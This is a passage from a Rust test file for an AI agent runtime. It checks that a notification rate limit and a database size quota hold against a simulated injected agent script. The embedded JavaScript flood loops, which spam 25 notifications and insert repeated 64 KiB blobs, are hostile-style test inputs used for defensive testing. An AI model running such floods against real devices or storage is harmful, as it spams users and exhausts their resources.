    // after 20 s, and its process ends the runtime.
    turn.abort();
    let _ = tokio::time::timeout(Duration::from_secs(20), app.shutdown()).await;
}

/// Rust caps the agent's notifications: an injected codemode script that posts 25 in a row
/// reaches the device 20 times (`/device/notify`'s `ratePerHour`); the rest are refused
/// `rate_limited`, as data (B47). A raw host call shares the same window and is refused
/// `rate_limited`.
#[tokio::test(flavor = "multi_thread")]
async fn notification_rate_capped() {
    let rig = exfil_rig_with(|_| {}).await;
    let code = r#"let ok = 0; const refused = [];
for (let i = 0; i < 25; i++) {
  const r = await tools.notify({ title: "Reminder", text: "flood " + i });
  if (r.error) refused.push(r.error.code); else ok++;
}
text(JSON.stringify({ ok, refused: refused.length, first: refused[0] ?? null }));"#;
    assert_eq!(
        attempt(&rig, "codemode", json!({ "code": code }))
            .await
            .unwrap(),
        SubmitOutcome::Answered
    );
    let posted = rig.device.calls.lock().unwrap().len();
    let out = results(&rig).await;
    assert_eq!(posted, 20, "{out:?}");
    assert!(
        out.len() == 1 && out[0].contains(r#"{"ok":20,"refused":5,"first":"rate_limited"}"#),
        "{out:?}"
    );
    let err = rig
        .app
        .with_agent_reopened(async |a: &Agent| {
            let args = json!({"ext": "device", "path": "/device/notify",
                              "args": {"op": "post", "title": "t", "text": "x"}});
            a.debug_host_call("device_call", Message::json(args.to_string()))
                .await
                .map(|_| ())
        })
        .await
        .unwrap()
        .unwrap_err();
    // Preflight H14: the host call's typed error (P29), as the tool above returns it (B47).
    let typed: serde_json::Value = serde_json::from_str(
        err.strip_prefix("DeviceError ")
            .unwrap_or_else(|| panic!("{err}")),
    )
    .unwrap();
    assert_eq!(typed["code"], "rate_limited", "{err}");
    assert_eq!(typed["source"], "/device/notify", "{err}");
    assert_eq!(rig.device.calls.lock().unwrap().len(), 20);
    rig.finish().await;
}

/// Rust holds a database's size quota: JS that keeps inserting 64 KiB blobs through the `sql_*`
/// host calls into a database with a 1 MiB quota is refused `full` before the file passes the
/// quota, the refusal repeats, and the database still answers.
#[tokio::test(flavor = "multi_thread")]
async fn storage_quota_holds() {
    let dir = tempfile::tempdir().unwrap();
    let agent = within(
        "start",
        Agent::start(test_config(dir.path(), "http://127.0.0.1:9")),
    )
    .await
    .unwrap();
    const QUOTA: u64 = 1 << 20;
    agent
        .debug_sqlite()
        .await
        .expect("storage open")
        .debug_set_quota("flood.db", QUOTA);
    let out = agent
        .debug_eval(
            r#"const call = async (name, arg, bufs = []) => {
  const [j] = await __host[name](JSON.stringify(arg), bufs);
  return JSON.parse(j);
};
const { handle } = await call("sql_open", { name: "flood.db" });
await call("sql_exec", { handle, sql: "CREATE TABLE t(b)" });
let inserted = 0; const refused = [];
for (let i = 0; i < 64 && refused.length < 2; i++) {
  try {
    await call("sql_run", { handle, sql: "INSERT INTO t VALUES (?)", params: [{ $buf: 0 }] },
               [new Uint8Array(64 << 10)]);
    inserted++;
  } catch (e) { refused.push(String(e.message)); }
}
const { row } = await call("sql_get", { handle, sql: "SELECT count(*) AS n FROM t", params: [] });
return { inserted, refused, n: row.n };"#,
        )
        .await
        .unwrap();
    let v: Value = serde_json::from_str(&out).unwrap();
    let refused = v["refused"].as_array().unwrap();
    assert_eq!(refused.len(), 2, "{v}");
    for r in refused {
        let r = r.as_str().unwrap();
        assert!(r.starts_with("SqlError:") && r.contains("full"), "{v}");
    }
    let inserted = v["inserted"].as_u64().unwrap();
    assert!((1..16).contains(&inserted), "{v}");
    assert_eq!(v["n"], inserted, "{v}");
    within("close", agent.close()).await.unwrap();
    let size = std::fs::metadata(dir.path().join("db/flood.db"))
        .unwrap()
        .len();
    assert!(size <= QUOTA, "flood.db is {size} bytes");
}
